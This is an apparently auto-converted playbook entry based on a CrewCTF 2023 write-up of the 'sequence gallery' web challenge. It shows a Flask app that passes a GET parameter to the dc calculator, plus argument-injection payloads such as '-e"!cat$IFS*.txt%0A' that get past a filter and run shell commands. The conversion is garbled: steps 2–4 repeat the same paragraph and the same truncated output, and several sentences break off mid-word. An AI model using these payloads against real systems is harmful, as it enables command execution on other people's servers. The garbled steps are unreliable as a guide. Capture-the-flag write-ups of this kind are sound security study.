---
id: challenge-sequence-gallery-f38592
name: sequence gallery
description: 101 solves / 100 points Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆
category: web
triggers: [sequence gallery, command_injection, crewctf 2023, sequence, gallery]
tools: [python, file]
artifacts: [.zip, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-9bc60c925c8b
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sequence gallery

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-9bc60c925c8b.json` (`TECH-6E3D1433321C3836`)
**Source validation:** `imported`

## When to use

- sequence gallery
- command_injection
- CrewCTF 2023

## Steps

### 1. Enumeration

Home page: In here, we can click the "View" button to see the output of each functions: In this challenge, we can download a file: In dist/src/main.py, we can see the web application's logic: In route /, when the sequence GET parameter is given, it'll strip out all rest of the path and ONLY extract the filename. Then, it'll append .dc to the filename. For example, parameter value power will become power.dc. Moreover, if the sequence GET parameter's value contains a space character ( ) or flag, i

```bash
┌[siunam♥Mercury]-(~/ctf/CrewCTF-2023/Web/sequence_gallery)-[2023.07.08|14:51:57(HKT)]
└> unzip sequence_gallery.zip
Archive:  sequence_gallery.zip
   creating: dist/
   creating: dist/src/
  inflating: dist/src/factorial.dc
  inflating: dist/src/fibonacchi.dc
  inflating: dist/src/flag.txt
  inflating: dist/src/main.py
  inflating: dist/src/power.dc
   creating: dist/src/templates/
  inflating: dist/src/templates/index.html
```

**Expected:** import os import sqlite3 import subprocess from flask import Flask, request, render_template app = Flask(__name__) @app.get('/') def index(): sequence = request.args.get('sequence', None) if sequence is None: return render_template('index.html') script_file = os.path.basename(sequence + '.dc') if ' ' in script_file or 'flag' in script_file: return ':(' proc = subprocess.run( ['dc', script_file], capture_output=True, text=True, timeout=1, ) output = proc.stdout return render_template('index.html'

### 2. Exploitation

Now, in subprocess.run() method it doesn't have Shell=True, however it doesn't mean it's not vulnerable. Our sequence GET parameter's value is being parsed as an argument in the dc command, thus it's very likely to be *vulnerable to argument injection*: Nice! We can now confirm it's vulnerable to argument injection. Hmm... I wonder what's dc in Linux... Let's install and view it's man page: With that said, it's basically a *calculator*. However, when I was reading the man page, I found this: Wow

```bash
-e !id
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/CrewCTF-2023/Web/sequence_gallery)-[2023.07.08|15:01:45(HKT)] └> sudo apt install dc [...] ┌[siunam♥Mercury]-(~/ctf/CrewCTF-2023/Web/sequence_gallery)-[2023.07.08|15:01:47(HKT)] └> man dc [...] DESCRIPTION dc is a reverse-polish desk calculator which supports unlimited precision arithmetic. It also allows you to define and call macros. Normally dc reads from the standard input; if any command arguments are given to it, they are filenames, and dc reads and executes the co

### 3. Exploitation (command 2)

Now, in subprocess.run() method it doesn't have Shell=True, however it doesn't mean it's not vulnerable. Our sequence GET parameter's value is being parsed as an argument in the dc command, thus it's very likely to be *vulnerable to argument injection*: Nice! We can now confirm it's vulnerable to argument injection. Hmm... I wonder what's dc in Linux... Let's install and view it's man page: With that said, it's basically a *calculator*. However, when I was reading the man page, I found this: Wow

```bash
-e"!id
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/CrewCTF-2023/Web/sequence_gallery)-[2023.07.08|15:01:45(HKT)] └> sudo apt install dc [...] ┌[siunam♥Mercury]-(~/ctf/CrewCTF-2023/Web/sequence_gallery)-[2023.07.08|15:01:47(HKT)] └> man dc [...] DESCRIPTION dc is a reverse-polish desk calculator which supports unlimited precision arithmetic. It also allows you to define and call macros. Normally dc reads from the standard input; if any command arguments are given to it, they are filenames, and dc reads and executes the co

### 4. Exploitation (command 3)

Now, in subprocess.run() method it doesn't have Shell=True, however it doesn't mean it's not vulnerable. Our sequence GET parameter's value is being parsed as an argument in the dc command, thus it's very likely to be *vulnerable to argument injection*: Nice! We can now confirm it's vulnerable to argument injection. Hmm... I wonder what's dc in Linux... Let's install and view it's man page: With that said, it's basically a *calculator*. However, when I was reading the man page, I found this: Wow

```bash
-e"!cat$IFS*.txt%0A
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/CrewCTF-2023/Web/sequence_gallery)-[2023.07.08|15:01:45(HKT)] └> sudo apt install dc [...] ┌[siunam♥Mercury]-(~/ctf/CrewCTF-2023/Web/sequence_gallery)-[2023.07.08|15:01:47(HKT)] └> man dc [...] DESCRIPTION dc is a reverse-polish desk calculator which supports unlimited precision arithmetic. It also allows you to define and call macros. Normally dc reads from the standard input; if any command arguments are given to it, they are filenames, and dc reads and executes the co

## Placeholders to review

`HKT`, `IFS`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
